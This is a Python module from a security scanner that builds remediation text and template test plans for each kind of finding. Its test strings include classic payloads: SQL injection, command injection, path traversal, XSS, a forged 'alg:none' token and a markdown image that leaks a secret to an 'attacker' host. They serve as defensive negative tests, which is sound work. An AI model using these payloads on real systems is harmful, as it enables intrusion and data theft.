"""Remediation Agent (deterministic half): template fixes and test plans. The AI agent only enriches high-impact items."""
from __future__ import annotations

from typing import List

from .util import SEV_RANK

IMPACT = {
    "Secrets": "Anyone who can read the repository, its forks, CI logs or AI assistant context can use this credential.",
    "Authentication": "Attackers may authenticate as other users or bypass login entirely.",
    "Authorization": "Users or agents can perform actions or read data beyond their permissions.",
    "Input Validation": "Attacker-controlled input can execute code, commands or queries on your systems.",
    "Output Encoding": "Malicious content can run in users' browsers or exfiltrate data through rendered output.",
    "Cryptography": "Protected data can be decrypted, forged or brute-forced.",
    "Transport Security": "Traffic (including credentials) can be intercepted or modified in transit.",
    "Logging": "Sensitive data ends up in logs that many people and systems can read.",
    "API Security": "The API can be abused to reach internal systems or manipulate data.",
    "Dependency Security": "A compromised or vulnerable third-party package runs with your application's privileges.",
    "Container Security": "A compromise of the workload can escalate to the host or cluster.",
    "Cloud Configuration": "Cloud resources or data may be exposed to the internet or over-privileged identities.",
    "AI Governance": "AI traffic bypasses enterprise controls (DLP, zero-retention contracts, quotas, audit).",
    "AI Supply Chain": "Loading the model/artifact can execute attacker code or silently change behaviour.",
    "AI Runtime": "Runaway agents can exhaust budgets or take unbounded actions.",
    "Prompt & Instruction Integrity": "Hidden or injected instructions can hijack every engineer's AI assistant.",
    "MCP Security": "Tool servers can be swapped, over-privileged or impersonated, giving attackers agent-level access.",
    "Data Protection": "Restricted or internal information can leak to unauthorized parties.",
    "Governance": "The solution cannot be inventoried, reviewed or audited as policy requires.",
}

TESTS = {
    "Secrets": {
        "unit": ["Assert the module reads the credential from env/secret store and fails closed when absent."],
        "security": ["Run `python .securecode/scg.py scan --all` and assert zero Secrets findings.", "Confirm the old credential is revoked (authentication with it fails)."],
    },
    "Input Validation": {
        "unit": ["Feed classic payloads (\"' OR 1=1--\", \"; id\", \"../../etc/passwd\", \"__import__('os')\") and assert they are rejected or treated as data."],
        "security": ["Add a negative test per payload class to the test suite; run DAST/semgrep rule for the CWE in CI."],
    },
    "Output Encoding": {
        "unit": ["Render `<img src=x onerror=alert(1)>` and `![x](https://attacker/?q=secret)` and assert they are escaped/stripped."],
        "security": ["CSP header blocks inline script and external images on pages rendering model output."],
    },
    "Authentication": {
        "unit": ["Unsigned / expired / wrong-audience tokens are rejected with 401."],
        "security": ["Attempt access with a forged 'alg:none' token and with no credentials; both must fail."],
    },
    "Authorization": {
        "unit": ["User A cannot read/modify user B's object (IDOR test); read-only agent cannot call write tools."],
        "security": ["Privilege-escalation test: tamper role/user_id fields in the request and assert 403."],
    },
    "Cryptography": {
        "unit": ["Round-trip encrypt/decrypt with the new algorithm; two encryptions of the same plaintext differ (random nonce)."],
        "security": ["Static check: no MD5/SHA1/DES/ECB remains (`scg.py scan --all`)."],
    },
    "Transport Security": {
        "unit": ["Client call against a self-signed endpoint fails certificate validation."],
        "security": ["Verify TLS >= 1.2 with `openssl s_client -tls1_1` failing against the service."],
    },
}
DEFAULT_TESTS = {
    "unit": ["Add a unit test reproducing the vulnerable input and asserting the secure behaviour."],
    "security": ["Re-run `python .securecode/scg.py scan --all` and confirm the finding is resolved."],
}
REGRESSION = ["Run the existing unit/integration suite to confirm functionality is preserved.",
              "Re-scan: `python .securecode/scg.py scan --changed` returns no new findings for this rule."]


def build(f: dict, cfg: dict) -> dict:
    fix = f.get("fix") or {}
    lang = f.get("language", "")
    code = fix.get("secure_code") or {}
    secure = code.get(lang) or code.get("javascript" if lang == "typescript" else lang) or (next(iter(code.values())) if code else "")
    tests = TESTS.get(f.get("category"), DEFAULT_TESTS)
    needs_ai = (SEV_RANK.get(f["severity"], 0) >= SEV_RANK.get(cfg.get("remediation_ai_min_severity", "high"), 3)
                and f.get("policy", {}).get("action") in ("block", "review"))
    return {
        "executive_explanation": f"{f['title']}. {IMPACT.get(f.get('category'), '')}".strip(),
        "technical_explanation": f.get("message", ""),
        "explanation": fix.get("summary") or f.get("message", ""),
        "secure_code": secure,
        "developer_instructions": fix.get("steps") or [fix.get("summary") or "Apply the secure pattern shown and remove the vulnerable construct."],
        "validation_steps": fix.get("validation") or ["Apply fix", f"Re-run scan and confirm {f['rule_id']} no longer reports {f['file']}:{f['line']}"],
        "unit_tests": tests.get("unit", DEFAULT_TESTS["unit"]),
        "security_test_cases": tests.get("security", DEFAULT_TESTS["security"]),
        "regression_test_cases": REGRESSION,
        "auto_fix": fix.get("auto_fix"),
        "ai_enrichment": "pending" if needs_ai else "not-required",
    }


def enrich(findings: List[dict], cfg: dict) -> None:
    for f in findings:
        f["remediation"] = build(f, cfg)
